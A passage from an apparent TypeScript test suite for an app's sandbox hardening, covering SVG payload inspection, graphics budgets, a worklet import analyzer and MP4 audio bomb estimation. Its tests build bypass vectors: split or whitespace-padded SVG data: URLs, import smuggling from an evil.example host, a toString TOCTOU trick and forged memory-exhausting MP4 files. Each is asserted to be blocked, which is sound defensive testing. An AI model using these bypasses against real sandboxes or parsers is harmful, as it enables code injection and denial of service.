      get size() { return this._bytes.byteLength; }
      get type() { return this._type; }
      slice(start = 0, end = this._bytes.byteLength, type = "") {
        return new MockBlob([this._bytes.slice(start, end)], { type });
      }
      async arrayBuffer() { return this._bytes.buffer.slice(this._bytes.byteOffset, this._bytes.byteOffset + this._bytes.byteLength); }
    }
    class MockResponse {
      constructor(body, type = "") { this._body = body; this._type = type; }
      async blob() { return new MockBlob([this._body], { type: this._type }); }
    }
    globalThis.Blob = MockBlob;
    globalThis.Response = MockResponse;
    URL.createObjectURL = () => "blob:mock/1";
    const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
    installGraphicsAllocationGuards();
    const evilSvg = ${JSON.stringify(evilSvgs[0])};
    const r33 = await new MockResponse(" ".repeat(64) + evilSvg, "text/plain").blob();
    assert.throws(() => URL.createObjectURL(r33), RangeError, "async Response.blob() >32B whitespace-padded SVG must be rejected");
    const r5000 = await new MockResponse(" ".repeat(5000) + evilSvg, "").blob();
    assert.throws(() => URL.createObjectURL(r5000), RangeError, "async Response.blob() >4096B whitespace-padded SVG must be rejected");
    const rClean = await new MockResponse(${JSON.stringify(cleanSvg)}, "image/svg+xml").blob();
    assert.equal(URL.createObjectURL(rClean), "blob:mock/1");
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", respBlobScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });
});

test("estimateEncodedAudioSamples catches MP4 audio tracks with missing/unknown hdlr and conservatively bounds .mp3-in-MP4 without esds", () => {
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    const dv = new DataView(out.buffer);
    dv.setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((s, p) => s + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
  const mvhd = new Uint8Array(20);
  new DataView(mvhd.buffer).setUint32(12, 48000, false);
  new DataView(mvhd.buffer).setUint32(16, 48000, false);
  const mdhd = new Uint8Array(20);
  new DataView(mdhd.buffer).setUint32(12, 48000, false);
  new DataView(mdhd.buffer).setUint32(16, 48000, false);

  const makeStsd = (fourcc: string, channels: number, sampleRate: number) => {
    const entry = new Uint8Array(36);
    const dv = new DataView(entry.buffer);
    dv.setUint32(0, 36, false);
    for (let i = 0; i < 4; i++) entry[4 + i] = fourcc.charCodeAt(i);
    dv.setUint16(24, channels, false);
    dv.setUint16(32, sampleRate, false);
    const body = new Uint8Array(8 + entry.length);
    new DataView(body.buffer).setUint32(4, 1, false);
    body.set(entry, 8);
    return box("stsd", body);
  };
  const makeStts = (sampleCount: number, sampleDelta: number) => {
    const body = new Uint8Array(16);
    const dv = new DataView(body.buffer);
    dv.setUint32(4, 1, false);
    dv.setUint32(8, sampleCount, false);
    dv.setUint32(12, sampleDelta, false);
    return box("stts", body);
  };

  // 1. Audio track with NO hdlr box and huge packet count must be detected and rejected.
  const noHdlrMp4 = concatU8(
    ftyp,
    box(
      "moov",
      concatU8(
        box("mvhd", mvhd),
        box("trak", box("mdia", concatU8(box("mdhd", mdhd), box("minf", box("stbl", concatU8(makeStsd("mp4a", 2, 48000), makeStts(200_000, 1024))))))),
      ),
    ),
  );
  assert.equal(estimateEncodedAudioSamples(noHdlrMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok, false, "MP4 audio track missing hdlr must not bypass sample budget");

  // 2. Audio track with unknown hdlr ("xxxx") must also be detected and rejected.
  const unknownHdlr = new Uint8Array(12);
  unknownHdlr.set([0x78, 0x78, 0x78, 0x78], 8);
  const unknownHdlrMp4 = concatU8(
    ftyp,
    box(
      "moov",
      concatU8(
        box("mvhd", mvhd),
        box("trak", box("mdia", concatU8(box("mdhd", mdhd), box("hdlr", unknownHdlr), box("minf", box("stbl", concatU8(makeStsd("mp4a", 2, 48000), makeStts(200_000, 1024))))))),
      ),
    ),
  );
  assert.equal(estimateEncodedAudioSamples(unknownHdlrMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok, false, "MP4 audio track with unknown hdlr must not bypass sample budget");

  // 3. `.mp3` sample entry without `esds` (forged 48 kHz / 1 ch stsd) must apply conservative 8 kHz / stereo resampling bound.
  const sounHdlr = new Uint8Array(12);
  sounHdlr.set([0x73, 0x6f, 0x75, 0x6e], 8);
  const mp3Mp4 = concatU8(
    ftyp,
    box(
      "moov",
      concatU8(
        box("mvhd", mvhd),
        box("trak", box("mdia", concatU8(box("mdhd", mdhd), box("hdlr", sounHdlr), box("minf", box("stbl", concatU8(makeStsd(".mp3", 1, 48000), makeStts(1000, 1152))))))),
      ),
    ),
  );
  const mp3Est = estimateEncodedAudioSamples(mp3Mp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000);
  assert.equal(mp3Est.ok, true);
  if (mp3Est.ok) {
    // 1000 packets * 2304 spp * 2 ch * (48000/8000 = 6) = 27,648,000 samples (bounded below 32M, far above forged 1 ch @ 48 kHz).
    assert.ok(mp3Est.samples >= 1000 * 2304 * 2 * 6, `expected conservative .mp3 resampling estimate, got ${mp3Est.samples}`);
  }
  const mp3Bomb = concatU8(
    ftyp,
    box(
      "moov",
      concatU8(
        box("mvhd", mvhd),
        box("trak", box("mdia", concatU8(box("mdhd", mdhd), box("hdlr", sounHdlr), box("minf", box("stbl", concatU8(makeStsd(".mp3", 1, 48000), makeStts(2000, 1152))))))),
      ),
    ),
  );
  assert.equal(estimateEncodedAudioSamples(mp3Bomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok, false, ".mp3-in-MP4 without esds must reject resampling bomb");
});

test("lockSandboxBuiltins seals Event, MessageEvent, CustomEvent, and PageTransitionEvent prototypes", () => {
  class FakeEvent {
    get type() { return "message"; }
  }
  class FakeMessageEvent extends FakeEvent {
    get source() { return null; }
    get origin() { return "null"; }
    get data() { return null; }
  }
  class FakeCustomEvent extends FakeEvent {
    get detail() { return null; }
  }
  class FakePageTransitionEvent extends FakeEvent {
    get persisted() { return false; }
  }
  const fakeTarget: Record<string, unknown> = {
    Event: FakeEvent,
    MessageEvent: FakeMessageEvent,
    CustomEvent: FakeCustomEvent,
    PageTransitionEvent: FakePageTransitionEvent,
  };
  lockSandboxBuiltins({ target: fakeTarget });
  for (const name of ["Event", "MessageEvent", "CustomEvent", "PageTransitionEvent"] as const) {
    const ctor = fakeTarget[name] as { prototype: object };
    assert.equal(Object.isExtensible(ctor.prototype), false, `${name}.prototype must be non-extensible`);
    const gDesc = Object.getOwnPropertyDescriptor(fakeTarget, name);
    assert.ok(gDesc && gDesc.configurable === false && gDesc.writable === false, `${name} global must be locked`);
  }
  assert.throws(
    () => Object.defineProperty(FakeMessageEvent.prototype, "origin", { get() { return "http://127.0.0.1:1420"; } }),
    TypeError,
    "MessageEvent.prototype.origin must reject getter hijacking",
  );
});

test("worklet module analyzer blocks for-of lexer desync across expression keywords and chained of expressions", () => {
  const analyze = createWorkletModuleAnalyzer();

  // Dynamic import() smuggling after unary/binary keywords + `of` inside `for (...)` headers.
  const dynamicVectors = [
    `let of = 1, u = "blob:x"; for (void of / import(u) / 1; false;) {}`,
    `let of = 1, u = "blob:x"; for (typeof of / import(u) / 1; false;) {}`,
    `let of = 1, u = "blob:x"; for (new of / import(u) / 1; false;) {}`,
    `let x = 0, of = 1, u = "blob:x"; for (x in of / import(u) / 1) {}`,
    `let x = 0, of = 1, u = "blob:x"; for (x instanceof of / import(u) / 1; false;) {}`,
    `let of = 1, u = "blob:x"; for (let x of of / import(u) / 1) {}`,
    `let of = 1, u = "blob:x"; for (let a = 1, b = of / import(u) / 1; false;) {}`,
    `function* g(of, u) { for (yield of / import(u) / 1; false;) {} }`,
  ];
  for (const src of dynamicVectors) {
    assert.throws(() => analyze(src), /Dynamic import\(\) is disabled/, `must block dynamic import in: ${src}`);
  }

  // Static import smuggling via template-literal desync after `for (void of / ...)` and `for (let x of of / ...)`.
  const staticSmuggleVoid = [
    `let of = 1;`,
    `for (void of / "/\`"; false;) {}`,
    `import "blob:https://evil.example/smuggled.js";`,
    `// \``,
  ].join("\n");
  const voidRes = analyze(staticSmuggleVoid);
  assert.ok(
    voidRes.specifiers.some((s) => s.value === "blob:https://evil.example/smuggled.js"),
    "must detect static import after for (void of / ...)",
  );

  const staticSmuggleSecondOf = [
    `let of = 1;`,
    `for (let x of of / "/\`") {}`,
    `import "blob:https://evil.example/second-of.js";`,
    `// \``,
  ].join("\n");
  const secondOfRes = analyze(staticSmuggleSecondOf);
  assert.ok(
    secondOfRes.specifiers.some((s) => s.value === "blob:https://evil.example/second-of.js"),
    "must detect static import after for (let x of of / ...)",
  );

  // Legitimate for-of headers with RegExp RHS or member-named keywords must still lex cleanly.
  assert.doesNotThrow(() => analyze(`for (let x of /abc/.exec("abc") || []) {}`));
  assert.doesNotThrow(() => analyze(`const a = { void: 0 }; for (a.void of /abc/.exec("abc") || []) {}`));
  assert.doesNotThrow(() => analyze(`for (new Foo().x of /abc/.exec("abc") || []) {}`));
});

test("SVG XML comments/CDATA/PIs, BOM-less UTF-16 SVG detection, and Blob single-nested-blob retyping are blocked", () => {
  const bigPng = new Uint8Array(33);
  bigPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52]);
  const dv = new DataView(bigPng.buffer);
  dv.setUint32(16, 50000, false);
  dv.setUint32(20, 50000, false);
  const bigPngB64 = Buffer.from(bigPng).toString("base64");

  const splitSvgs = [
    `<svg xmlns="http://www.w3.org/2000/svg"><style>svg{background:url("da<!-- -->ta:image/png;base64,${bigPngB64}")}</style></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><style>svg{background:url("da<![CDATA[ta:image/png;base64,${bigPngB64}]]>")}</style></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><style>svg{background:url("da<?pi?>ta:image/png;base64,${bigPngB64}")}</style></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><style>svg{background:url("\\000064<!-- -->ata:image/png;base64,${bigPngB64}")}</style></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><style>svg{background:url("\\64 <!-- -->ata:image/png;base64,${bigPngB64}")}</style></svg>`,
  ];
  for (const svg of splitSvgs) {
    assert.equal(inspectSvgPayload(new TextEncoder().encode(svg)).ok, false, `must reject split SVG: ${svg.slice(0, 70)}`);
  }

  // BOM-less UTF-16BE and UTF-16LE SVG payloads.
  const rawEvilSvg = `<svg xmlns="http://www.w3.org/2000/svg"><image href="data:image/png;base64,${bigPngB64}"/></svg>`;
  const utf16LeNoBom = new Uint8Array(Buffer.from(rawEvilSvg, "utf16le"));
  const utf16BeNoBom = new Uint8Array(utf16LeNoBom.length);
  for (let i = 0; i + 1 < utf16LeNoBom.length; i += 2) {
    utf16BeNoBom[i] = utf16LeNoBom[i + 1];
    utf16BeNoBom[i + 1] = utf16LeNoBom[i];
  }
  assert.equal(inspectSvgPayload(utf16BeNoBom).ok, false, "must reject BOM-less UTF-16BE SVG");
  assert.equal(inspectSvgPayload(utf16LeNoBom).ok, false, "must reject BOM-less UTF-16LE SVG");

  // BOM-less UTF-16BE Blob creation must be rejected by URL.createObjectURL on native Blob.
  const blobScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";
    installGraphicsAllocationGuards();
    const beBytes = new Uint8Array(${JSON.stringify([...utf16BeNoBom])});
    const b1 = new Blob([beBytes]);
    assert.throws(() => URL.createObjectURL(b1), RangeError, "BOM-less UTF-16BE SVG blob must be rejected even when untyped");
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", blobScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });

  // Test single-nested-Blob and Blob.prototype.slice image/XML retyping with a Web-standard Blob mock
  // (avoids Node's internal Blob constructor/slice interactions when Blob.prototype.constructor is locked).
  const sliceBlobScript = `
    import assert from "node:assert/strict";
    class MockBlob {
      constructor(parts = [], opts = {}) {
        const chunks = [];
        const enc = new TextEncoder();
        for (const p of parts) {
          if (typeof p === "string") chunks.push(enc.encode(p));
          else if (p instanceof Uint8Array) chunks.push(p);
          else if (p instanceof MockBlob) chunks.push(p._bytes);
        }
        const total = chunks.reduce((s, c) => s + c.byteLength, 0);
        this._bytes = new Uint8Array(total);
        let off = 0;
        for (const c of chunks) { this._bytes.set(c, off); off += c.byteLength; }
        this._type = String(opts?.type ?? "");
      }
      get size() { return this._bytes.byteLength; }
      get type() { return this._type; }
      slice(start = 0, end = this._bytes.byteLength, type = "") {
        return new MockBlob([this._bytes.slice(start, end)], { type });
      }
      async arrayBuffer() { return this._bytes.buffer.slice(this._bytes.byteOffset, this._bytes.byteOffset + this._bytes.byteLength); }
    }
    globalThis.Blob = MockBlob;
    URL.createObjectURL = () => "blob:mock/1";
    const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
    installGraphicsAllocationGuards();
    const beBytes = new Uint8Array(${JSON.stringify([...utf16BeNoBom])});
    const b1 = new Blob([beBytes]);
    assert.throws(() => URL.createObjectURL(b1), RangeError, "BOM-less UTF-16BE SVG blob must be rejected even when untyped");
    const benign = new Blob(["hello plain text"], { type: "text/plain" });
    assert.equal(URL.createObjectURL(benign), "blob:mock/1");
    const retypedSvg = new Blob([benign], { type: "image/svg+xml" });
    assert.throws(() => URL.createObjectURL(retypedSvg), RangeError, "retyping a nested Blob to image/svg+xml must not inherit safe verdict");
    const retypedXml = new Blob([benign], { type: "application/xml" });
    assert.throws(() => URL.createObjectURL(retypedXml), RangeError, "retyping a nested Blob to application/xml must not inherit safe verdict");
    const slicedPlain = benign.slice(0, benign.size, "text/plain");
    assert.equal(URL.createObjectURL(slicedPlain), "blob:mock/1");
    const slicedXml = benign.slice(0, benign.size, "application/xml");
    assert.throws(() => URL.createObjectURL(slicedXml), RangeError, "slice() retyping to application/xml must not inherit safe verdict");
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", sliceBlobScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });
});

test("MP4 pre-decode estimator rejects unparsed esds codecs (Vorbis 0xdd), unknown audio fourccs, and conservatively floors MP3-in-MP4", () => {
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    new DataView(out.buffer).setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
  const mvhd = new Uint8Array(20);
  new DataView(mvhd.buffer).setUint32(12, 384000, false);
  new DataView(mvhd.buffer).setUint32(16, 1000, false);
  const mdhd = new Uint8Array(20);
  new DataView(mdhd.buffer).setUint32(12, 384000, false);
  new DataView(mdhd.buffer).setUint32(16, 1000, false);
  const sounHdlr = new Uint8Array(12);
  sounHdlr.set([0x73, 0x6f, 0x75, 0x6e], 8);
  const makeStts = (count: number, delta: number): Uint8Array => {
    const body = new Uint8Array(16);
    const dv = new DataView(body.buffer);
    dv.setUint32(4, 1, false);
    dv.setUint32(8, count, false);
    dv.setUint32(12, delta, false);
    return box("stts", body);
  };
  const makeEsdsWithOti = (oti: number): Uint8Array => {
    // FullBox header (4B) + ES_DescrTag(0x03) -> DecoderConfigDescrTag(0x04) with OTI
    const decCfg = new Uint8Array([0x04, 13, oti, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    const esDescr = new Uint8Array(5 + decCfg.length);
    esDescr[0] = 0x03;
    esDescr[1] = 3 + decCfg.length;
    esDescr.set(decCfg, 5);
    const body = new Uint8Array(4 + esDescr.length);
    body.set(esDescr, 4);
    return box("esds", body);
  };
  const makeStsdQt2 = (fourcc: string, fSr: number, ch: number, child?: Uint8Array): Uint8Array => {
    const ent = new Uint8Array(64 + (child ? child.length : 0));
    const dv = new DataView(ent.buffer);
    dv.setUint16(8, 2, false); // qtVer = 2
    dv.setFloat64(28, fSr, false);
    dv.setUint32(36, ch, false);
    if (child) ent.set(child, 64);
    const entryBox = box(fourcc, ent);
    const hdr = new Uint8Array(8);
    new DataView(hdr.buffer).setUint32(4, 1, false);
    return box("stsd", concatU8(hdr, entryBox));
  };
  const wrapMp4 = (stsd: Uint8Array, stts: Uint8Array): Uint8Array =>
    concatU8(ftyp, box("moov", concatU8(box("mvhd", mvhd), box("trak", box("mdia", concatU8(box("mdhd", mdhd), box("hdlr", sounHdlr), box("minf", box("stbl", concatU8(stsd, stts)))))))));

  // 1. ESDS with OTI 0xdd (Vorbis-in-MP4) must fail closed.
  const vorbisMp4 = wrapMp4(makeStsdQt2("mp4a", 384000, 2, makeEsdsWithOti(0xdd)), makeStts(1000, 1));
  assert.equal(estimateEncodedAudioSamples(vorbisMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 384000).ok, false, "Vorbis OTI 0xdd in MP4 esds must fail closed");

  // 2. ESDS with OTI 0x6b (MP3-in-MP4) + forged 384 kHz stsd must apply 8 kHz conservative floor and reject bomb.
  const mp3EsdsBomb = wrapMp4(makeStsdQt2("mp4a", 384000, 2, makeEsdsWithOti(0x6b)), makeStts(1000, 1));
  assert.equal(estimateEncodedAudioSamples(mp3EsdsBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 384000).ok, false, "MP3 OTI 0x6b with 384 kHz target must enforce 8 kHz resampling floor");

  // 3. Unknown audio fourcc (e.g. QuickTime ms\x00\x55) must fail closed.
  const unknownFourccMp4 = wrapMp4(makeStsdQt2("ms\x00\x55", 384000, 2), makeStts(100, 1));
  assert.equal(estimateEncodedAudioSamples(unknownFourccMp4, MAX_UNTRUSTED_AUDIO_SAMPLES, 384000).ok, false, "unknown audio fourcc must fail closed");

  // 4. mp4a without esds (forged 384 kHz stsd) must apply 8 kHz floor against resampling OOM.
  const bareMp4aBomb = wrapMp4(makeStsdQt2("mp4a", 384000, 2), makeStts(100, 1));
  assert.equal(estimateEncodedAudioSamples(bareMp4aBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 384000).ok, false, "mp4a without explicit codec config must apply 8 kHz floor");
});

test("variadic DOM coercion, Document.prototype.adoptNode, moveBefore, and canvas attribute removal guards enforce CSS and graphics budgets", () => {
  const bigPng = new Uint8Array(33);
  bigPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52]);
  const dv = new DataView(bigPng.buffer);
  dv.setUint32(16, 50000, false);
  dv.setUint32(20, 50000, false);
  const bigPngB64 = Buffer.from(bigPng).toString("base64");

  // 1. Frame sandbox: variadic non-Node object coercion, double-coercion TOCTOU, adoptNode, and moveBefore.
  // Run in-process (matching the History lockdown test above) so Node 22 subprocess startup never races with
  // installUntrustedFrameSandbox disabling globalThis.WebAssembly.
  class FakeNode {
    _nodeType: number;
    _tagName: string;
    _data: string;
    _parent: FakeNode | null = null;
    _children: FakeNode[] = [];
    constructor(nodeType: number, tagName = "", data = "") {
      this._nodeType = nodeType;
      this._tagName = tagName;
      this._data = data;
    }
    get nodeType() { return this._nodeType; }
    get nodeName() { return this._tagName || "#text"; }
    get data() { return this._data; }
    set data(v: string) { this._data = String(v); }
    get nodeValue() { return this._nodeType === 3 || this._nodeType === 4 ? this._data : null; }
    get textContent(): string {
      if (this._nodeType === 3 || this._nodeType === 4) return this._data;
      return this._children.map((c) => c.textContent).join("");
    }
    get parentNode(): FakeNode | null { return this._parent; }
    get parentElement(): FakeNode | null { return this._parent && this._parent._nodeType === 1 ? this._parent : null; }
    get firstChild(): FakeNode | null { return this._children[0] ?? null; }
    get nextSibling(): FakeNode | null {
      if (!this._parent) return null;
      const idx = this._parent._children.indexOf(this);
      return idx >= 0 ? (this._parent._children[idx + 1] ?? null) : null;
    }
    _detach(child: FakeNode) {
      if (child._parent) {
        const i = child._parent._children.indexOf(child);
        if (i >= 0) child._parent._children.splice(i, 1);
        child._parent = null;
      }
    }
    appendChild(child: FakeNode) {
      this._detach(child);
      child._parent = this;
      this._children.push(child);
      return child;
    }
    insertBefore(child: FakeNode, ref: FakeNode | null) {
      this._detach(child);
      child._parent = this;
      const idx = ref ? this._children.indexOf(ref) : -1;
      if (idx >= 0) this._children.splice(idx, 0, child);
      else this._children.push(child);
      return child;
    }
    replaceChild(n: FakeNode, o: FakeNode) { this.insertBefore(n, o); this._detach(o); return o; }
    removeChild(c: FakeNode) { this._detach(c); return c; }
  }
  class FakeElement extends FakeNode {
    constructor(tag: string) { super(1, tag.toUpperCase()); }
    get tagName() { return this._tagName; }
    get localName() { return this._tagName.toLowerCase(); }
    querySelectorAll() { return []; }
    append(...items: unknown[]) {
      for (const it of items) {
        const node = it instanceof FakeNode ? it : new FakeNode(3, "", String(it));
        this.appendChild(node);
      }
    }
    prepend(...items: unknown[]) {
      for (let i = items.length - 1; i >= 0; i--) {
        const it = items[i];
        const node = it instanceof FakeNode ? it : new FakeNode(3, "", String(it));
        this.insertBefore(node, this._children[0] ?? null);
      }
    }
    replaceChildren(...items: unknown[]) {
      for (const c of [...this._children]) this._detach(c);
      this.append(...items);
    }
    before() {}
    after() {}
    replaceWith() {}
    remove() { if (this._parent) this._parent._detach(this); }
    moveBefore(node: FakeNode, ref: FakeNode | null) { this.insertBefore(node, ref); }
  }
  class FakeCharacterData extends FakeNode {
    before(...items: unknown[]) {
      if (!this._parent) return;
      for (const it of items) {
        const node = it instanceof FakeNode ? it : new FakeNode(3, "", String(it));
        this._parent.insertBefore(node, this);
      }
    }
    after() {}
    replaceWith() {}
    remove() { if (this._parent) this._parent._detach(this); }
  }
  class FakeDocument extends FakeNode {
    constructor() { super(9, "#document"); }
    adoptNode(node: FakeNode) {
      this._detach(node);
      return node;
    }
    append() {}
    prepend() {}
    replaceChildren() {}
    moveBefore(node: FakeNode, ref: FakeNode | null) { this.insertBefore(node, ref); }
  }

  const g = globalThis as Record<string, unknown>;
  const savedDomGlobals = {
    Node: g.Node,
    Element: g.Element,
    CharacterData: g.CharacterData,
    Document: g.Document,
  };
  try {
    Object.defineProperty(globalThis, "Node", { value: FakeNode, configurable: true, writable: true });
    Object.defineProperty(globalThis, "Element", { value: FakeElement, configurable: true, writable: true });
    Object.defineProperty(globalThis, "CharacterData", { value: FakeCharacterData, configurable: true, writable: true });
    Object.defineProperty(globalThis, "Document", { value: FakeDocument, configurable: true, writable: true });
    installUntrustedFrameSandbox({ label: "test-frame" });

    const style = new FakeElement("style");

    // Non-Node object coercion must be rejected on append/prepend/replaceChildren/before.
    assert.throws(
      () => style.append({ toString: () => `body{background:url("data:image/png;base64,${bigPngB64}")}` }),
      RangeError,
      "style.append({ toString }) with oversized data: PNG must be rejected",
    );
    // Double-coercion TOCTOU: toString() returning safe first then evil second must only be called once.
    let toStringCalls = 0;
    const toctou = {
      toString() {
        toStringCalls++;
        return toStringCalls === 1 ? "body{color:red}" : `body{background:url("data:image/png;base64,${bigPngB64}")}`;
      },
    };
    style.append(toctou);
    assert.equal(toStringCalls, 1, "variadic append must coerce non-Node argument at most once");
    assert.equal(style.textContent, "body{color:red}");

    // Split text nodes inside <style> rejoined by Document.prototype.adoptNode or Element.prototype.moveBefore.
    const style2 = new FakeElement("style");
    const t1 = new FakeCharacterData(3, "", 'body{background:url("data');
    const t2 = new FakeCharacterData(3, "", "X");
    const t3 = new FakeCharacterData(3, "", `:image/png;base64,${bigPngB64}")}`);
    style2.appendChild(t1);
    style2.appendChild(t2);
    style2.appendChild(t3);
    const doc = new FakeDocument();
    assert.throws(() => doc.adoptNode(t2), RangeError, "document.adoptNode detaching separator text inside <style> must be rejected");
    const otherDiv = new FakeElement("div");
    assert.throws(() => otherDiv.moveBefore(t2, null), RangeError, "moveBefore detaching separator text inside <style> must be rejected");
    assert.throws(
      () => t1.before({ toString: () => `body{background:url("data:image/png;base64,${bigPngB64}")}` }),
      RangeError,
      "CharacterData.before({ toString }) inside <style> must be rejected",
    );
  } finally {
    for (const [k, v] of Object.entries(savedDomGlobals)) {
      if (v === undefined) delete g[k];
      else Object.defineProperty(globalThis, k, { value: v, configurable: true, writable: true });
    }
  }

  // 2. Graphics budget: canvas attribute removal APIs must charge the default 300x150 backing store.
  const canvasAttrScript = `
    import assert from "node:assert/strict";

    class FakeAttr {
      constructor(owner, localName, value, ns = null) {
        this._owner = owner;
        this._localName = localName;
        this._value = String(value);
        this._ns = ns;
      }
      get ownerElement() { return this._owner; }
      get localName() { return this._localName; }
      get namespaceURI() { return this._ns; }
      get value() { return this._value; }
      set value(v) { this._value = String(v); }
    }
    class FakeNamedNodeMap {
      constructor(owner) { this._owner = owner; }
      item(i) {
        const keys = [...this._owner._attrs.keys()];
        return keys[i] ? this._owner._attrs.get(keys[i]) : null;
      }
      setNamedItem(attr) {
        this._owner._attrs.set(attr.localName, attr);
        this._owner._syncAttr(attr.localName, attr.value);
        return attr;
      }
      setNamedItemNS(attr) { return this.setNamedItem(attr); }
      removeNamedItem(name) {
        const a = this._owner._attrs.get(name);
        this._owner._attrs.delete(name);
        this._owner._resetAttr(name);
        return a;
      }
      removeNamedItemNS(_ns, name) { return this.removeNamedItem(name); }
    }
    class FakeElement {
      constructor() {
        this._attrs = new Map();
        this._attrMap = new FakeNamedNodeMap(this);
      }
      get attributes() { return this._attrMap; }
      hasAttribute(n) { return this._attrs.has(n); }
      setAttribute(n, v) { this._attrs.set(n, new FakeAttr(this, n, v)); this._syncAttr?.(n, v); }
      setAttributeNS(_ns, n, v) { this.setAttribute(n, v); }
      setAttributeNode(a) { this._attrs.set(a.localName, a); this._syncAttr?.(a.localName, a.value); return a; }
      setAttributeNodeNS(a) { return this.setAttributeNode(a); }
      removeAttribute(n) { this._attrs.delete(n); this._resetAttr?.(n); }
      removeAttributeNS(_ns, n) { this.removeAttribute(n); }
      removeAttributeNode(a) { this.removeAttribute(a.localName); return a; }
      toggleAttribute(n, force) {
        const has = this._attrs.has(n);
        if (force === undefined ? has : !force) { this.removeAttribute(n); return false; }
        if (!has) { this.setAttribute(n, ""); }
        return true;
      }
    }
    class FakeCanvas extends FakeElement {
      constructor() { super(); this._w = 300; this._h = 150; }
      get width() { return this._w; }
      set width(v) { this._w = Number(v); this._attrs.set("width", new FakeAttr(this, "width", v)); }
      get height() { return this._h; }
      set height(v) { this._h = Number(v); this._attrs.set("height", new FakeAttr(this, "height", v)); }
      _syncAttr(n, v) {
        if (n === "width") this._w = Number(v) || 300;
        if (n === "height") this._h = Number(v) || 150;
      }
      _resetAttr(n) {
        if (n === "width") this._w = 300;
        if (n === "height") this._h = 150;
      }
    }
    globalThis.Attr = FakeAttr;
    globalThis.NamedNodeMap = FakeNamedNodeMap;
    globalThis.Element = FakeElement;
    globalThis.HTMLCanvasElement = FakeCanvas;

    const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
    // Tight 2 MiB budget: 1x4096 (16 KiB) fits easily, while removing width resets to 300x4096 (~4.9 MiB > 2 MiB).
    installGraphicsAllocationGuards({ maxLiveGraphicsBytes: 2 * 1024 * 1024, maxDim: 4096 });
    const makeSmallWide = () => {
      const c = new FakeCanvas();
      c.width = 1;
      c.height = 4096;
      return c;
    };

    assert.throws(() => makeSmallWide().removeAttribute("width"), RangeError, "removeAttribute('width') must enforce graphicsBudget");
    assert.throws(() => makeSmallWide().removeAttributeNS(null, "width"), RangeError, "removeAttributeNS(null, 'width') must enforce graphicsBudget");
    assert.throws(() => makeSmallWide().toggleAttribute("width", false), RangeError, "toggleAttribute('width', false) must enforce graphicsBudget");
    assert.throws(() => makeSmallWide().toggleAttribute("width"), RangeError, "toggleAttribute('width') must enforce graphicsBudget");
    const cNode = makeSmallWide();
    const wAttr = cNode._attrs.get("width");
    assert.throws(() => cNode.removeAttributeNode(wAttr), RangeError, "removeAttributeNode(width) must enforce graphicsBudget");
    const cMap = makeSmallWide();
    assert.throws(() => cMap.attributes.removeNamedItem("width"), RangeError, "attributes.removeNamedItem('width') must enforce graphicsBudget");
    const cMapNs = makeSmallWide();
    assert.throws(() => cMapNs.attributes.removeNamedItemNS(null, "width"), RangeError, "attributes.removeNamedItemNS(null, 'width') must enforce graphicsBudget");
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", canvasAttrScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });
});

test("packaged QA CDP/handle require disposable profile, QA isolates external credentials, and inference/bridge guard edge cases", () => {
  // 1. Packaged builds reject OMNISYNTH_QA_PORT and --omnisynth-qa unless qaConsentAllowed is true.
  assert.equal(resolveTrustedQaPort("9333", { isPackaged: true, cliMode: false, qaConsentAllowed: false }), null);
  assert.equal(resolveTrustedQaPort("9333", { isPackaged: true, cliMode: false, qaConsentAllowed: true }), "9333");
  assert.equal(resolveTrustedQaPort("9333", { isPackaged: false, cliMode: false, qaConsentAllowed: false }), "9333");
  assert.equal(resolveTrustedQaPort("9333", { isPackaged: false, cliMode: true, qaConsentAllowed: true }), null);

  assert.equal(shouldExposeQaDebugHandle({ isPackaged: true, qaConsentAllowed: false, qaPort: "9333" }), false);
  assert.equal(shouldExposeQaDebugHandle({ isPackaged: true, qaConsentAllowed: false, qaPort: null }), false);
